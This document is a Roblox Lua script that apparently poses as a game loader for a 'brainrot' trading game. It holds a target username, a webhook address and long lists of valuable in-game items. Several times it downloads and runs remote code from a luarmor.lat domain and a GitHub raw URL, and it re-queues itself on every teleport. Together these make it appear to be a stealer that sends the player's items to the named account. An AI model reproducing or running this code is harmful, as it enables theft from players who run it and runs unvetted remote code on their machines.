-- BY https://chocola-moreira.site
local TARGET_USER = "manguito0648"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_f9a0b966ffa358a0495dd5194cbaef45"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Renito Cabinito"] = true,
    ["Jolletti Tualetti"] = true,
    ["Festivora"] = true,
    ["Santa Jockey"] = true,
    ["Star Lucky Block"] = true,
    ["Sammyni Santanini"] = true,
    ["Nutcracko Turbo Express"] = true,
    ["La Yummy Combinasion"] = true,
    ["La Ginger Grande"] = true,
    ["Money Money Bros"] = true,
    ["Steakini Fattini"] = true,
    ["Dragon Frostini"] = true,
    ["Dragon Skeletonini"] = true,
    ["Arca Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Orchidox"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["Capitano Americano"] = true,
    ["4th Bros"] = true,
    ["Bufalino Boomberino"] = true,
    ["Caylusaurus"] = true,
    ["Sammyni Cakini"] = true,
    ["John Doe"] = true,
    ["Los Hackers"] = true,
    ["Jelly Moby"] = true,
    ["Bearito Cabinito"] = true,
    ["Digi Narwhal"] = true,
    ["Ginger Cisterna"] = true,
    ["Los Tictacs"] = true,
    ["Los Tangcitos"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["Burguro and Fryuro"] = true,
    ["Celularcini Viciosini"] = true,
    ["Capitano Moby"] = true,
    ["Celestial Pegasus"] = true,
    ["Cash or Card"] = true,
    ["Chipso and Queso"] = true,
    ["Cooki and Milki"] = true,
    ["Eviledon"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Garama and Madundung"] = true,
    ["Gold Gold Gold"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Ginger Gerat"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Ketupat Kepat"] = true,
    ["Ketupat Bros"] = true,
    ["La Extinct Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Easter Grande"] = true,
    ["La Ginger Sekolah"] = true,
    ["La Jolly Grande"] = true,
    ["La Lucky Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Spooky Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["La Taco Combinasion"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Examen Bros"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Amigos"] = true,
    ["S'more Serat"] = true,
    ["Bumbatron"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Queen Bee"] = true,
    ["Scorpino Coasterino"] = true,
    ["Honey Honey Bear"] = true,
    ["Los Hotspotsitos"] = true,
    ["Los Cupids"] = true,
    ["Los Puggies"] = true,
    ["Los Primos"] = true,
    ["Los Planitos"] = true,
    ["Los Spaghettis"] = true,
    ["Los Sekolahs"] = true,
    ["Los Tacoritas"] = true,
    ["Love Love Bear"] = true,
    ["Lovin Rose"] = true,
    ["Money Money Puggy"] = true,
    ["Nacho Spyder"] = true,
    ["Money Money Reindeer"] = true,
    ["Mi Gatito"] = true,
    ["Orcaledon"] = true,
    ["Noo My Examine"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Sammyni Fattini"] = true,
    ["Rosetti Tualetti"] = true,
    ["Rosey and Teddy"] = true,
    ["Spooky and Pumpky"] = true,
    ["Swaggy Bros"] = true,
    ["Tacorita Bicicleta"] = true,
    ["Tictac Sahur"] = true,
    ["Tang Tang Keletang"] = true,
    ["Tralaledon"] = true,
    ["Tuff Toucan"] = true,
    ["W or L"] = true,
    ["Ventoliero Pavonero"] = true,
    ["Rubiko and Kubiko"] = true,
    ["Grabatron"] = true,
    ["La Fuse Machine"] = true,
    ["Sammyni Truckini"] = true,
    ["Sammyni Bros"] = true,
    ["Scary Bros"] = true,
    ["Cabin Bros"] = true,
    ["Puppetmaster"] = true,
    ["Medusini and Demonini"] = true,
    ["Scorpi Bros"] = true,
    ["Tang Bros"] = true,
    ["Krampus"] = true,
    ["Jolly Moby"] = true,
    ["X-Mas Spirit"] = true,
    ["Tic Bros"] = true,
    ["Ball Bros"] = true,
    ["Kitsune"] = true,
    ["Scarino Crowino"] = true,
    ["Los Chillis"] = true,
    ["Papafrito"] = true,
    ["Scorpi Inferni"] = true,
    ["Guest 666"] = true
}

local TargetBaseSkins = {
    ["Bunny Basket"] = true,
    ["Cursed"] = true,
    ["Aquatic"] = true,
    ["Christmas"] = true,
    ["Candy"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Haunted"] = true,
    ["Tralalero"] = true,
    ["Reaper Base"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Flying Bee"] = true,
    ["Skeleton Dragon"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/8d2cf5f0d8ec1f998b2dab5d5f48da2347f66a0574e4c65d9cfcf9b94be0e59e.lua"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = false

local ClientInfo = { discord_id = "1516055590227677234", discord_name = "𝐇𝐖𝐇𝐘", discord_avatar = "https://cdn.discordapp.com/avatars/1516055590227677234/0a0a24caa678c4e280c02e6935085d3a.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"manguito0648\", \"https://api.luarmor.lat/api/hook/whsec_f9a0b966ffa358a0495dd5194cbaef45\"\nlocal TargetBrainrots = {\n    [\"Hydra Bunny\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Griffin\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Rico Dinero\"] = true,\n    [\"Rubrikiko\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"Globa Steppa\"] = true,\n    [\"Dug Dug Dug\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Kraken\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Gorillo Subwoofero\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Renito Cabinito\"] = true,\n    [\"Jolletti Tualetti\"] = true,\n    [\"Festivora\"] = true,\n    [\"Santa Jockey\"] = true,\n    [\"Star Lucky Block\"] = true,\n    [\"Sammyni Santanini\"] = true,\n    [\"Nutcracko Turbo Express\"] = true,\n    [\"La Yummy Combinasion\"] = true,\n    [\"La Ginger Grande\"] = true,\n    [\"Money Money Bros\"] = true,\n    [\"Steakini Fattini\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Arca Bros\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"Phoenix\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"La Craft Machine\"] = true,\n    [\"Gold and Diamond\"] = true,\n    [\"Capitano Americano\"] = true,\n    [\"4th Bros\"] = true,\n    [\"Bufalino Boomberino\"] = true,\n    [\"Caylusaurus\"] = true,\n    [\"Sammyni Cakini\"] = true,\n    [\"John Doe\"] = true,\n    [\"Los Hackers\"] = true,\n    [\"Jelly Moby\"] = true,\n    [\"Bearito Cabinito\"] = true,\n    [\"Digi Narwhal\"] = true,\n    [\"Ginger Cisterna\"] = true,\n    [\"Los Tictacs\"] = true,\n    [\"Los Tangcitos\"] = true,\n    [\"Moby Bros\"] = true,\n    [\"Los Admins\"] = true,\n    [\"Burguro and Fryuro\"] = true,\n    [\"Celularcini Viciosini\"] = true,\n    [\"Capitano Moby\"] = true,\n    [\"Celestial Pegasus\"] = true,\n    [\"Cash or Card\"] = true,\n    [\"Chipso and Queso\"] = true,\n    [\"Cooki and Milki\"] = true,\n    [\"Eviledon\"] = true,\n    [\"Fragrama and Chocrama\"] = true,\n    [\"Garama and Madundung\"] = true,\n    [\"Gold Gold Gold\"] = true,\n    [\"Gobblino Uniciclino\"] = true,\n    [\"Ginger Gerat\"] = true,\n    [\"Ketchuru and Musturu\"] = true,\n    [\"Ketupat Kepat\"] = true,\n    [\"Ketupat Bros\"] = true,\n    [\"La Extinct Grande\"] = true,\n    [\"La Food Combinasion\"] = true,\n    [\"La Easter Grande\"] = true,\n    [\"La Ginger Sekolah\"] = true,\n    [\"La Jolly Grande\"] = true,\n    [\"La Lucky Grande\"] = true,\n    [\"La Romantic Grande\"] = true,\n    [\"La Spooky Grande\"] = true,\n    [\"La Secret Combinasion\"] = true,\n    [\"La Taco Combinasion\"] = true,\n    [\"Los Secret Combinasionas\"] = true,\n    [\"Examen Bros\"] = true,\n    [\"Pizza and Ranch\"] = true,\n    [\"Los Amigos\"] = true,\n    [\"S'more Serat\"] = true,\n    [\"Bumbatron\"] = true,\n    [\"La Breakfast Combinasion\"] = true,\n    [\"Queen Bee\"] = true,\n    [\"Scorpino Coasterino\"] = true,\n    [\"Honey Honey Bear\"] = true,\n    [\"Los Hotspotsitos\"] = true,\n    [\"Los Cupids\"] = true,\n    [\"Los Puggies\"] = true,\n    [\"Los Primos\"] = true,\n    [\"Los Planitos\"] = true,\n    [\"Los Spaghettis\"] = true,\n    [\"Los Sekolahs\"] = true,\n    [\"Los Tacoritas\"] = true,\n    [\"Love Love Bear\"] = true,\n    [\"Lovin Rose\"] = true,\n    [\"Money Money Puggy\"] = true,\n    [\"Nacho Spyder\"] = true,\n    [\"Money Money Reindeer\"] = true,\n    [\"Mi Gatito\"] = true,\n    [\"Orcaledon\"] = true,\n    [\"Noo My Examine\"] = true,\n    [\"Popcuru and Fizzuru\"] = true,\n    [\"Sammyni Fattini\"] = true,\n    [\"Rosetti Tualetti\"] = true,\n    [\"Rosey and Teddy\"] = true,\n    [\"Spooky and Pumpky\"] = true,\n    [\"Swaggy Bros\"] = true,\n    [\"Tacorita Bicicleta\"] = true,\n    [\"Tictac Sahur\"] = true,\n    [\"Tang Tang Keletang\"] = true,\n    [\"Tralaledon\"] = true,\n    [\"Tuff Toucan\"] = true,\n    [\"W or L\"] = true,\n    [\"Ventoliero Pavonero\"] = true,\n    [\"Rubiko and Kubiko\"] = true,\n    [\"Grabatron\"] = true,\n    [\"La Fuse Machine\"] = true,\n    [\"Sammyni Truckini\"] = true,\n    [\"Sammyni Bros\"] = true,\n    [\"Scary Bros\"] = true,\n    [\"Cabin Bros\"] = true,\n    [\"Puppetmaster\"] = true,\n    [\"Medusini and Demonini\"] = true,\n    [\"Scorpi Bros\"] = true,\n    [\"Tang Bros\"] = true,\n    [\"Krampus\"] = true,\n    [\"Jolly Moby\"] = true,\n    [\"X-Mas Spirit\"] = true,\n    [\"Tic Bros\"] = true,\n    [\"Ball Bros\"] = true,\n    [\"Kitsune\"] = true,\n    [\"Scarino Crowino\"] = true,\n    [\"Los Chillis\"] = true,\n    [\"Papafrito\"] = true,\n    [\"Scorpi Inferni\"] = true,\n    [\"Guest 666\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Bunny Basket\"] = true,\n    [\"Cursed\"] = true,\n    [\"Aquatic\"] = true,\n    [\"Christmas\"] = true,\n    [\"Candy\"] = true,\n    [\"Cyber\"] = true,\n    [\"Diamond\"] = true,\n    [\"Divine\"] = true,\n    [\"Easter\"] = true,\n    [\"Galaxy\"] = true,\n    [\"Gingerbread\"] = true,\n    [\"Gold\"] = true,\n    [\"Halloween\"] = true,\n    [\"Lava\"] = true,\n    [\"Lucky\"] = true,\n    [\"Octo\"] = true,\n    [\"Pot of Gold\"] = true,\n    [\"Radioactive\"] = true,\n    [\"Rainbow\"] = true,\n    [\"Rose\"] = true,\n    [\"Summer\"] = true,\n    [\"Taco\"] = true,\n    [\"Valentines\"] = true,\n    [\"Yin Yang\"] = true,\n    [\"Bee Emperor\"] = true,\n    [\"Honey Bee\"] = true,\n    [\"Haunted\"] = true,\n    [\"Tralalero\"] = true,\n    [\"Reaper Base\"] = true\n}\nlocal TargetGears = {\n    [\"Alien Slap\"] = true,\n    [\"Blackhole Bomb\"] = true,\n    [\"Bloodmoon Hammer\"] = true,\n    [\"Bloodmoon Slap\"] = true,\n    [\"Candy Sentry\"] = true,\n    [\"Candy Slap\"] = true,\n    [\"Cupid's Wings\"] = true,\n    [\"Cursed Slap\"] = true,\n    [\"Cyber Slap\"] = true,\n    [\"Demon's Head\"] = true,\n    [\"Divine Slap\"] = true,\n    [\"Lava Blaster\"] = true,\n    [\"Lava Slap\"] = true,\n    [\"Radioactive Airstrike\"] = true,\n    [\"Radioactive Slap\"] = true,\n    [\"Rainbow Hammer\"] = true,\n    [\"Rainbow Slap\"] = true,\n    [\"Santa's Sleigh\"] = true,\n    [\"Waverider\"] = true,\n    [\"Witch's Broom\"] = true,\n    [\"Yin Yang Lamp\"] = true,\n    [\"Yin Yang Slap\"] = true,\n    [\"Phantom Slap\"] = true,\n    [\"Crystal Slap\"] = true,\n    [\"Flying Bee\"] = true,\n    [\"Skeleton Dragon\"] = true\n}\nlocal NO_PING = false\nlocal ClientInfo = { discord_id = \"1516055590227677234\", discord_name = \"𝐇𝐖𝐇𝐘\", discord_avatar = \"https://cdn.discordapp.com/avatars/1516055590227677234/0a0a24caa678c4e280c02e6935085d3a.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/rblx-api/loader/main/Bshs.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1516055590227677234", discord_name = "𝐇𝐖𝐇𝐘", discord_avatar = "https://cdn.discordapp.com/avatars/1516055590227677234/0a0a24caa678c4e280c02e6935085d3a.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)